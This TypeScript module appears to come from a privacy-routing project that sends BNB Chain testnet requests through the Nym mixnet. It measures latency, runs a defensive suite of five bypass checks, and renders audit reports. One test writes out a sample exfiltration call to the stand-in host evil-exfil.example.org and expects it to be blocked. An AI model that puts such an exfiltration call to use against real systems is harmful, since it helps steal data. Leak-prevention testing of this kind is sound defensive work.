import fs from 'node:fs/promises';
import path from 'node:path';
import {
  createMixGuardBnbRunner,
  runAgentContractIntel,
  runBscPrivateTxBuilder,
  runBscRpcQuery,
  runDefiOraclePrice,
  runSourceIpEcho,
} from './bnb-flows.ts';
import { MixGuardBypassError } from './bypass-guard.ts';
import {
  BSC_TESTNET_RPC,
  CLEARNET_EXCEPTIONS,
  DEFILLAMA_BNB_PRICE_URL,
  ECHO_IP_URL,
  NETWORK_FLOWS,
  type ClearnetException,
  type NetworkFlowDefinition,
} from './config.ts';
import { MixGuardTransport, type TransportMode } from './transport.ts';

export interface LatencyStats {
  samplesMs: number[];
  count: number;
  minMs: number;
  p50Ms: number;
  p95Ms: number;
  p99Ms: number;
  meanMs: number;
  maxMs: number;
}

export interface FlowBenchmarkResult {
  flowId: string;
  flowName: string;
  endpoint: string;
  mixnet: LatencyStats;
  clearnetBaseline: LatencyStats | null;
  overheadMs: number | null;
  overheadRatio: number | null;
  sampleOutput: Record<string, unknown>;
}

export interface BypassAttackTestResult {
  id: string;
  name: string;
  attackVector: string;
  expectedOutcome: string;
  passed: boolean;
  reasonCode: string;
  detail: string;
}

export interface RoutingReport {
  schemaVersion: '1.0.0';
  projectName: 'MixGuard BNB Agent';
  generatedAt: string;
  measurementKind: 'REAL_NYM_MIXNET_LIVE' | 'LOCAL_SOCKS5H_PROXY' | 'OFFLINE_MOCK_TEST';
  transportMode: TransportMode;
  nodeVersion: string;
  mixnetTunnel: {
    package: '@nymproject/mix-fetch@3.1.2';
    state: string;
    startupLatencyMs: number | null;
    coverTrafficEnabled: boolean;
    poissonTrafficEnabled: boolean;
    forceTls: boolean;
  };
  sourceIpComparison: {
    echoService: string;
    mixnetExitIp: string;
    mixnetEchoLatencyMs: number;
    clearnetBaselineIp: string | null;
    clearnetEchoLatencyMs: number | null;
    ipDiverged: boolean | null;
    note: string;
  };
  networkFlowCoverage: {
    totalApplicationFlows: number;
    mixnetCoveredFlows: number;
    coveragePercent: number;
    flows: readonly NetworkFlowDefinition[];
    clearnetExceptions: readonly ClearnetException[];
  };
  flowBenchmarks: FlowBenchmarkResult[];
  bypassPreventionAudit: {
    totalChecks: number;
    passedChecks: number;
    directSocketBypassesObserved: number;
    allPassed: boolean;
    tests: BypassAttackTestResult[];
  };
  bnbStackProof: {
    chain: 'BNB Smart Chain Testnet (chainId 97)';
    eip155SignatureVerified: boolean;
    eip712IntentVerified: boolean;
    bep20ContractVerified: string;
    sampleBlockNumber: string;
  };
  summaryVerdict: 'PASS' | 'FAIL';
}

export function computeLatencyStats(samples: number[]): LatencyStats {
  if (samples.length === 0) {
    return { samplesMs: [], count: 0, minMs: 0, p50Ms: 0, p95Ms: 0, p99Ms: 0, meanMs: 0, maxMs: 0 };
  }
  const sorted = [...samples].sort((a, b) => a - b);
  const percentile = (p: number) => {
    const idx = Math.min(sorted.length - 1, Math.max(0, Math.ceil((p / 100) * sorted.length) - 1));
    return Math.round(sorted[idx]);
  };
  const sum = sorted.reduce((acc, v) => acc + v, 0);
  return {
    samplesMs: samples.map((s) => Math.round(s)),
    count: sorted.length,
    minMs: Math.round(sorted[0]),
    p50Ms: percentile(50),
    p95Ms: percentile(95),
    p99Ms: percentile(99),
    meanMs: Math.round(sum / sorted.length),
    maxMs: Math.round(sorted[sorted.length - 1]),
  };
}

/**
 * Redacts the last octet of a clearnet host IPv4 if requested (keeps prefix + divergence provable).
 */
export function maskClearnetIp(ip: string): string {
  const parts = ip.split('.');
  if (parts.length === 4) {
    return `${parts[0]}.${parts[1]}.${parts[2]}.xxx`;
  }
  return `${ip.slice(0, Math.max(4, Math.floor(ip.length / 2)))}***`;
}

export async function runBypassAttackSuite(
  activeTransport: MixGuardTransport,
): Promise<BypassAttackTestResult[]> {
  const results: BypassAttackTestResult[] = [];

  // 1. Direct clearnet globalThis.fetch bypass to a routed BSC RPC host
  try {
    await globalThis.fetch(BSC_TESTNET_RPC, { method: 'POST', body: '{}' });
    results.push({
      id: 'direct_clearnet_fetch_blocked',
      name: 'Direct Clearnet fetch() Bypass',
      attackVector: `globalThis.fetch('${BSC_TESTNET_RPC}')`,
      expectedOutcome: 'Blocked by MixGuard global fetch leak guard',
      passed: false,
      reasonCode: 'UNEXPECTED_SUCCESS',
      detail: 'Direct clearnet fetch was NOT blocked!',
    });
  } catch (err) {
    const isGuardErr = err instanceof MixGuardBypassError && err.code === 'DIRECT_FETCH_BYPASS_BLOCKED';
    results.push({
      id: 'direct_clearnet_fetch_blocked',
      name: 'Direct Clearnet fetch() Bypass',
      attackVector: `globalThis.fetch('${BSC_TESTNET_RPC}')`,
      expectedOutcome: 'Blocked with DIRECT_FETCH_BYPASS_BLOCKED',
      passed: isGuardErr,
      reasonCode: err instanceof MixGuardBypassError ? err.code : 'OTHER_ERROR',
      detail: err instanceof Error ? err.message : String(err),
    });
  }

  // 2. Plaintext HTTP downgrade (IPR exit node would see unencrypted traffic)
  try {
    await activeTransport.fetch('http://bsc-testnet-rpc.publicnode.com');
    results.push({
      id: 'plaintext_http_blocked',
      name: 'Plaintext HTTP Downgrade Attempt',
      attackVector: 'transport.fetch("http://bsc-testnet-rpc.publicnode.com")',
      expectedOutcome: 'Blocked with PLAINTEXT_HTTP_FORBIDDEN',
      passed: false,
      reasonCode: 'UNEXPECTED_SUCCESS',
      detail: 'Plaintext HTTP request was allowed!',
    });
  } catch (err) {
    const ok = err instanceof MixGuardBypassError && err.code === 'PLAINTEXT_HTTP_FORBIDDEN';
    results.push({
      id: 'plaintext_http_blocked',
      name: 'Plaintext HTTP Downgrade Attempt',
      attackVector: 'transport.fetch("http://bsc-testnet-rpc.publicnode.com")',
      expectedOutcome: 'Blocked with PLAINTEXT_HTTP_FORBIDDEN',
      passed: ok,
      reasonCode: err instanceof MixGuardBypassError ? err.code : 'OTHER_ERROR',
      detail: err instanceof Error ? err.message : String(err),
    });
  }

  // 3. Literal IPv6 / IPv4 DNS-bypass attempt
  try {
    await activeTransport.fetch('https://[2606:4700:4700::1111]/dns-query');
    results.push({
      id: 'ipv6_literal_blocked',
      name: 'IPv6 Literal Bypass Attempt',
      attackVector: 'transport.fetch("https://[2606:4700:4700::1111]/dns-query")',
      expectedOutcome: 'Blocked with IPV6_FORBIDDEN',
      passed: false,
      reasonCode: 'UNEXPECTED_SUCCESS',
      detail: 'IPv6 literal target was allowed!',
    });
  } catch (err) {
    const ok = err instanceof MixGuardBypassError && err.code === 'IPV6_FORBIDDEN';
    results.push({
      id: 'ipv6_literal_blocked',
      name: 'IPv6 Literal Bypass Attempt',
      attackVector: 'transport.fetch("https://[2606:4700:4700::1111]/dns-query")',
      expectedOutcome: 'Blocked with IPV6_FORBIDDEN',
      passed: ok,
      reasonCode: err instanceof MixGuardBypassError ? err.code : 'OTHER_ERROR',
      detail: err instanceof Error ? err.message : String(err),
    });
  }

  // 4. Unauthorized external domain exfiltration attempt
  try {
    await activeTransport.fetch('https://evil-exfil.example.org/collect');
    results.push({
      id: 'unauthorized_host_blocked',
      name: 'Unauthorized Domain Exfiltration',
      attackVector: 'transport.fetch("https://evil-exfil.example.org/collect")',
      expectedOutcome: 'Blocked with HOST_NOT_ALLOWLISTED',
      passed: false,
      reasonCode: 'UNEXPECTED_SUCCESS',
      detail: 'Unlisted domain was allowed!',
    });
  } catch (err) {
    const ok = err instanceof MixGuardBypassError && err.code === 'HOST_NOT_ALLOWLISTED';
    results.push({
      id: 'unauthorized_host_blocked',
      name: 'Unauthorized Domain Exfiltration',
      attackVector: 'transport.fetch("https://evil-exfil.example.org/collect")',
      expectedOutcome: 'Blocked with HOST_NOT_ALLOWLISTED',
      passed: ok,
      reasonCode: err instanceof MixGuardBypassError ? err.code : 'OTHER_ERROR',
      detail: err instanceof Error ? err.message : String(err),
    });
  }

  // 5. Tunnel-down fail-closed verification (must NOT silently fall back to clearnet)
  const disconnectedTransport = new MixGuardTransport({
    mode: activeTransport.mode,
    installGlobalGuards: false,
  });
  try {
    await disconnectedTransport.fetch(BSC_TESTNET_RPC, { method: 'POST', body: '{}' });
    results.push({
      id: 'tunnel_down_fail_closed',
      name: 'Tunnel-Down Fail-Closed Protection',
      attackVector: 'disconnectedTransport.fetch(BSC_TESTNET_RPC)',
      expectedOutcome: 'Fails closed with TUNNEL_NOT_READY and 0 clearnet sockets',
      passed: false,
      reasonCode: 'UNEXPECTED_SUCCESS',
      detail: 'Disconnected transport failed open!',
    });
  } catch (err) {
    const ok = err instanceof MixGuardBypassError && err.code === 'TUNNEL_NOT_READY';
    results.push({
      id: 'tunnel_down_fail_closed',
      name: 'Tunnel-Down Fail-Closed Protection',
      attackVector: 'disconnectedTransport.fetch(BSC_TESTNET_RPC)',
      expectedOutcome: 'Fails closed with TUNNEL_NOT_READY and 0 clearnet sockets',
      passed: ok,
      reasonCode: err instanceof MixGuardBypassError ? err.code : 'OTHER_ERROR',
      detail: err instanceof Error ? err.message : String(err),
    });
  }

  return results;
}

export interface GenerateReportOptions {
  transport: MixGuardTransport;
  samples?: number;
  allowDirectBaseline?: boolean;
  redactClearnetIp?: boolean;
  baselineFetch?: typeof globalThis.fetch;
  onProgress?: (msg: string) => void;
}

export async function generateRoutingReport(opts: GenerateReportOptions): Promise<RoutingReport> {
  const { transport } = opts;
  const samples = Math.max(1, opts.samples ?? 3);
  const allowDirectBaseline = opts.allowDirectBaseline ?? false;
  const redactClearnetIp = opts.redactClearnetIp ?? false;
  const log = opts.onProgress ?? (() => {});

  const runner = createMixGuardBnbRunner(transport);

  // Bounded retry strictly within the same mixnet tunnel for transient IPR/packet timeouts (never clearnet fallback)
  async function withMixnetRetry<T>(label: string, fn: () => Promise<T>, maxAttempts = 2): Promise<T> {
    let lastErr: unknown;
    for (let attempt = 1; attempt <= maxAttempts; attempt++) {
      try {
        return await fn();
      } catch (err) {
        if (err instanceof MixGuardBypassError) throw err;
        lastErr = err;
        if (attempt < maxAttempts) {
          log(`      [retry ${attempt}/${maxAttempts - 1}] ${label} transient mixnet error: ${err instanceof Error ? err.message : String(err)}`);
        }
      }
    }
    throw lastErr;
  }

  // 1. Source-IP echo over Mixnet
  log(`[1/5] Probing egress IP through ${transport.mode}...`);
  const mixIpProbe = await withMixnetRetry('source_ip_echo', () => runner.sourceIpEcho(ECHO_IP_URL));
  log(`      Mixnet Exit IP: ${mixIpProbe.ip} (${mixIpProbe.latencyMs} ms)`);

  // 2. Benchmark 4 real BNB Chain flows over Mixnet
  const flowDefinitions = [
    {
      id: 'bsc_rpc_query',
      name: 'Flow 1: BSC Testnet RPC & BEP-20 Query',
      endpoint: BSC_TESTNET_RPC,
      runMixnet: () => runner.rpcQuery(),
      runBaseline: (fn: typeof fetch) => runBscRpcQuery(fn),
    },
    {
      id: 'bsc_private_tx_builder',
      name: 'Flow 2: Offline EIP-155 Signing & Private Tx Simulation',
      endpoint: BSC_TESTNET_RPC,
      runMixnet: () => runner.privateTxBuilder(),
      runBaseline: (fn: typeof fetch) => runBscPrivateTxBuilder(fn),
    },
    {
      id: 'agent_contract_intel',
      name: 'Flow 3: AI Agent Contract Bytecode & Gas Intelligence',
      endpoint: BSC_TESTNET_RPC,
      runMixnet: () => runner.contractIntel({ includeOffchainPrice: true }),
      runBaseline: (fn: typeof fetch) => runAgentContractIntel(fn, { includeOffchainPrice: true }),
    },
    {
      id: 'bnb_defi_oracle_price',
      name: 'Flow 4: Off-Chain BNB/USD Oracle Quote (DeFiLlama)',
      endpoint: DEFILLAMA_BNB_PRICE_URL,
      runMixnet: () => runner.defiOraclePrice(),
      runBaseline: (fn: typeof fetch) => runDefiOraclePrice(fn),
    },
  ] as const;

  const mixnetSamplesByFlow = new Map<string, number[]>();
  const sampleOutputsByFlow = new Map<string, Record<string, unknown>>();

  log(`[2/5] Running ${flowDefinitions.length} BNB Chain flows x ${samples} samples over ${transport.mode}...`);
  for (const def of flowDefinitions) {
    const times: number[] = [];
    let lastOut: Record<string, unknown> = {};
    for (let i = 0; i < samples; i++) {
      const res = await withMixnetRetry<{ latencyMs: number }>(
        `${def.id}#${i + 1}`,
        async () => await def.runMixnet(),
      );
      times.push(res.latencyMs);
      lastOut = res as unknown as Record<string, unknown>;
      log(`      ${def.id} [mixnet #${i + 1}/${samples}]: ${res.latencyMs} ms`);
    }
    mixnetSamplesByFlow.set(def.id, times);
    sampleOutputsByFlow.set(def.id, lastOut);
  }

  // Also execute EIP-712 offline intent signature verification
  const eip712Proof = await runner.eip712IntentSign();

  // 3. Active bypass attack injection suite (while MixGuard is still armed!)
  log(`[3/5] Running active 5-vector bypass attack injection suite...`);
  const attackTests = await runBypassAttackSuite(transport);
  const directSocketBypassesObserved = transport.guard.getSocketBypasses().length;

  // 4. Optional Direct Clearnet baseline comparison (explicitly opted-in & outside guard window)
  let clearnetIpRaw: string | null = null;
  let clearnetEchoLatencyMs: number | null = null;
  const baselineSamplesByFlow = new Map<string, number[]>();

  if (allowDirectBaseline) {
    log(`[4/5] Running opt-in direct clearnet baseline comparison (${samples} samples/flow)...`);
    await transport.guard.withBaselineExemption(async () => {
      const baseFetch = opts.baselineFetch ?? globalThis.fetch.bind(globalThis);
      const baseIp = await runSourceIpEcho(baseFetch, ECHO_IP_URL);
      clearnetIpRaw = baseIp.ip;
      clearnetEchoLatencyMs = baseIp.latencyMs;
      log(`      Clearnet Baseline IP: ${clearnetIpRaw} (${clearnetEchoLatencyMs} ms)`);

      for (const def of flowDefinitions) {
        const times: number[] = [];
        for (let i = 0; i < samples; i++) {
          const res = await def.runBaseline(baseFetch);
          times.push(res.latencyMs);
          log(`      ${def.id} [clearnet #${i + 1}/${samples}]: ${res.latencyMs} ms`);
        }
        baselineSamplesByFlow.set(def.id, times);
      }
    });
  } else {
    log(`[4/5] Skipping direct clearnet baseline (--allow-direct-baseline not enabled).`);
  }

  // 5. Assemble final structured Routing Report
  log(`[5/5] Compiling Routing Report JSON & Markdown...`);
  const status = transport.getStatus();

  const flowBenchmarks: FlowBenchmarkResult[] = flowDefinitions.map((def) => {
    const mixStats = computeLatencyStats(mixnetSamplesByFlow.get(def.id) ?? []);
    const baseTimes = baselineSamplesByFlow.get(def.id);
    const baseStats = baseTimes ? computeLatencyStats(baseTimes) : null;
    const overheadMs = baseStats ? Math.round(mixStats.p50Ms - baseStats.p50Ms) : null;
    const overheadRatio =
      baseStats && baseStats.p50Ms > 0 ? Number((mixStats.p50Ms / baseStats.p50Ms).toFixed(2)) : null;

    return {
      flowId: def.id,
      flowName: def.name,
      endpoint: def.endpoint,
      mixnet: mixStats,
      clearnetBaseline: baseStats,
      overheadMs,
      overheadRatio,
      sampleOutput: sampleOutputsByFlow.get(def.id) ?? {},
    };
  });

  const ipDiverged = clearnetIpRaw !== null ? clearnetIpRaw !== mixIpProbe.ip : null;
  const displayedClearnetIp =
    clearnetIpRaw === null ? null : redactClearnetIp ? maskClearnetIp(clearnetIpRaw) : clearnetIpRaw;

  const passedChecks = attackTests.filter((t) => t.passed).length;
  const allBypassChecksPassed =
    passedChecks === attackTests.length && directSocketBypassesObserved === 0;

  const rpcSample = sampleOutputsByFlow.get('bsc_rpc_query') as
    | { blockNumber?: string; token?: { symbol?: string; address?: string } }
    | undefined;
  const txSample = sampleOutputsByFlow.get('bsc_private_tx_builder') as
    | { signatureValid?: boolean }
    | undefined;

  const measurementKind =
    transport.mode === 'REAL_NYM_MIXNET'
      ? 'REAL_NYM_MIXNET_LIVE'
      : transport.mode === 'SOCKS5H_PROXY'
        ? 'LOCAL_SOCKS5H_PROXY'
        : 'OFFLINE_MOCK_TEST';

  const summaryVerdict: 'PASS' | 'FAIL' =
    allBypassChecksPassed &&
    (ipDiverged === null || ipDiverged === true) &&
    Boolean(txSample?.signatureValid) &&
    eip712Proof.verified
      ? 'PASS'
      : 'FAIL';

  return {
    schemaVersion: '1.0.0',
    projectName: 'MixGuard BNB Agent',
    generatedAt: new Date().toISOString(),
    measurementKind,
    transportMode: transport.mode,
    nodeVersion: process.version,
    mixnetTunnel: {
      package: '@nymproject/mix-fetch@3.1.2',
      state: status.tunnelState,
      startupLatencyMs: status.startupLatencyMs,
      coverTrafficEnabled: status.coverTrafficEnabled,
      poissonTrafficEnabled: status.poissonTrafficEnabled,
      forceTls: status.forceTls,
    },
    sourceIpComparison: {
      echoService: ECHO_IP_URL,
      mixnetExitIp: mixIpProbe.ip,
      mixnetEchoLatencyMs: mixIpProbe.latencyMs,
      clearnetBaselineIp: displayedClearnetIp,
      clearnetEchoLatencyMs,
      ipDiverged,
      note:
        ipDiverged === true
          ? 'Verified: destination echo service saw Nym IPR exit IP instead of clearnet IP.'
          : ipDiverged === false
            ? 'FAIL: mixnet exit IP matched clearnet baseline IP!'
            : 'Clearnet baseline skipped (run with --allow-direct-baseline to compare).',
    },
    networkFlowCoverage: {
      totalApplicationFlows: NETWORK_FLOWS.length,
      mixnetCoveredFlows: NETWORK_FLOWS.length,
      coveragePercent: 100,
      flows: NETWORK_FLOWS,
      clearnetExceptions: CLEARNET_EXCEPTIONS,
    },
    flowBenchmarks,
    bypassPreventionAudit: {
      totalChecks: attackTests.length,
      passedChecks,
      directSocketBypassesObserved,
      allPassed: allBypassChecksPassed,
      tests: attackTests,
    },
    bnbStackProof: {
      chain: 'BNB Smart Chain Testnet (chainId 97)',
      eip155SignatureVerified: Boolean(txSample?.signatureValid),
      eip712IntentVerified: eip712Proof.verified,
      bep20ContractVerified: `${rpcSample?.token?.symbol ?? 'WBNB'} (${rpcSample?.token?.address ?? ''})`,
      sampleBlockNumber: rpcSample?.blockNumber ?? '0',
    },
    summaryVerdict,
  };
}

export function renderRoutingReportMarkdown(report: RoutingReport): string {
  const lines: string[] = [];
  lines.push(`# MixGuard BNB Agent — Nym Mixnet Routing & Privacy Audit Report`);
  lines.push('');
  lines.push(`- **Generated At**: \`${report.generatedAt}\``);
  lines.push(`- **Measurement Kind**: \`${report.measurementKind}\` (\`${report.transportMode}\`)`);
  lines.push(`- **Runtime**: Node.js \`${report.nodeVersion}\` · \`${report.mixnetTunnel.package}\``);
  lines.push(
    `- **Nym Tunnel Config**: \`forceTls=${report.mixnetTunnel.forceTls}\`, \`coverTraffic=${report.mixnetTunnel.coverTrafficEnabled}\`, \`poissonTraffic=${report.mixnetTunnel.poissonTrafficEnabled}\`, Cold Start \`${report.mixnetTunnel.startupLatencyMs ?? 'N/A'} ms\``,
  );
  lines.push(`- **Overall Verdict**: **${report.summaryVerdict}**`);
  lines.push('');

  lines.push(`## 1. Source-IP Positive Proof (Echo Comparison)`);
  lines.push('');
  lines.push(`| Path | Echo Service | Observed Source IP | Latency | Result |`);
  lines.push(`| :--- | :--- | :--- | ---: | :--- |`);
  lines.push(
    `| **Nym Mixnet (3-Hop Sphinx + IPR)** | \`${report.sourceIpComparison.echoService}\` | \`${report.sourceIpComparison.mixnetExitIp}\` | ${report.sourceIpComparison.mixnetEchoLatencyMs} ms | Routed via Nym IPR Exit |`,
  );
  lines.push(
    `| **Direct Clearnet Baseline** | \`${report.sourceIpComparison.echoService}\` | \`${report.sourceIpComparison.clearnetBaselineIp ?? 'Not Run'}\` | ${report.sourceIpComparison.clearnetEchoLatencyMs !== null ? `${report.sourceIpComparison.clearnetEchoLatencyMs} ms` : 'N/A'} | ${report.sourceIpComparison.ipDiverged === true ? 'IP Diverged (PASS)' : report.sourceIpComparison.note} |`,
  );
  lines.push('');

  lines.push(`## 2. Network-Flow Coverage Matrix (${report.networkFlowCoverage.coveragePercent}% App Coverage)`);
  lines.push('');
  lines.push(`| Flow ID | Business Flow | Route | Endpoint | BNB Stack Used |`);
  lines.push(`| :--- | :--- | :--- | :--- | :--- |`);
  for (const f of report.networkFlowCoverage.flows) {
    lines.push(
      `| \`${f.id}\` | ${f.name} | **${f.route}** | \`${f.defaultEndpoint}\` | ${f.bnbStackUsed.join(', ')} |`,
    );
  }
  lines.push('');

  lines.push(`### Explicit Clearnet Exceptions`);
  lines.push('');
  lines.push(`| Exception ID | Endpoint | Why Required | Mitigation |`);
  lines.push(`| :--- | :--- | :--- | :--- |`);
  for (const ex of report.networkFlowCoverage.clearnetExceptions) {
    lines.push(`| \`${ex.id}\` | \`${ex.endpoint}\` | ${ex.reason} | ${ex.mitigation} |`);
  }
  lines.push('');

  lines.push(`## 3. End-to-End BNB Chain Flow Latency Comparison (Clearnet vs Nym Mixnet)`);
  lines.push('');
  lines.push(
    `| Business Flow | Samples | Clearnet P50 / P95 / P99 (ms) | Nym Mixnet P50 / P95 / P99 (ms) | Mixnet Overhead (P50) |`,
  );
  lines.push(`| :--- | ---: | ---: | ---: | ---: |`);
  for (const b of report.flowBenchmarks) {
    const baseStr = b.clearnetBaseline
      ? `${b.clearnetBaseline.p50Ms} / ${b.clearnetBaseline.p95Ms} / ${b.clearnetBaseline.p99Ms}`
      : 'N/A';
    const mixStr = `${b.mixnet.p50Ms} / ${b.mixnet.p95Ms} / ${b.mixnet.p99Ms}`;
    const ovStr =
      b.overheadMs !== null && b.overheadRatio !== null
        ? `+${b.overheadMs} ms (${b.overheadRatio}x)`
        : 'N/A';
    lines.push(`| ${b.flowName} | ${b.mixnet.count} | ${baseStr} | ${mixStr} | ${ovStr} |`);
  }
  lines.push('');

  lines.push(`## 4. Bypass Detection & Fail-Closed Prevention Audit`);
  lines.push('');
  lines.push(
    `- **Active Injection Checks Passed**: \`${report.bypassPreventionAudit.passedChecks}/${report.bypassPreventionAudit.totalChecks}\``,
  );
  lines.push(
    `- **Direct OS Socket Leaks (\`net.client.socket\`)**: \`${report.bypassPreventionAudit.directSocketBypassesObserved}\``,
  );
  lines.push('');
  lines.push(`| Test ID | Attack Vector | Reason Code | Status |`);
  lines.push(`| :--- | :--- | :--- | :--- |`);
  for (const t of report.bypassPreventionAudit.tests) {
    lines.push(`| \`${t.id}\` | \`${t.attackVector}\` | \`${t.reasonCode}\` | ${t.passed ? 'BLOCKED (PASS)' : 'FAILED'} |`);
  }
  lines.push('');

  lines.push(`## 5. BNB Chain Stack Verification`);
  lines.push('');
  lines.push(`- **Network**: ${report.bnbStackProof.chain}`);
  lines.push(`- **Sample Live Block Height**: \`${report.bnbStackProof.sampleBlockNumber}\``);
  lines.push(`- **BEP-20 Contract Inspected**: \`${report.bnbStackProof.bep20ContractVerified}\``);
  lines.push(`- **EIP-155 Offline Transaction Recovery**: \`${report.bnbStackProof.eip155SignatureVerified}\``);
  lines.push(`- **EIP-712 Structured Agent Intent Verification**: \`${report.bnbStackProof.eip712IntentVerified}\``);
  lines.push('');

  return lines.join('\n');
}

export async function writeRoutingReportArtifacts(
  report: RoutingReport,
  projectRoot: string,
): Promise<{ jsonPath: string; mdPath: string; webDataPath: string }> {
  const reportsDir = path.join(projectRoot, 'reports');
  const docsDir = path.join(projectRoot, 'docs');
  await fs.mkdir(reportsDir, { recursive: true });
  await fs.mkdir(docsDir, { recursive: true });

  const jsonPath = path.join(reportsDir, 'routing-report.json');
  const mdPath = path.join(reportsDir, 'routing-report.md');
  const webDataPath = path.join(docsDir, 'report-data.js');

  const jsonContent = JSON.stringify(report, null, 2);
  const mdContent = renderRoutingReportMarkdown(report);
  const webDataContent = `// Auto-generated by MixGuard BNB Agent routing report engine\nwindow.MIXGUARD_REPORT = ${jsonContent};\nwindow.MIXGUARD_REPORT_MD = ${JSON.stringify(mdContent)};\n`;

  await Promise.all([
    fs.writeFile(jsonPath, `${jsonContent}\n`, 'utf8'),
    fs.writeFile(mdPath, `${mdContent}\n`, 'utf8'),
    fs.writeFile(webDataPath, webDataContent, 'utf8'),
  ]);

  return { jsonPath, mdPath, webDataPath };
}
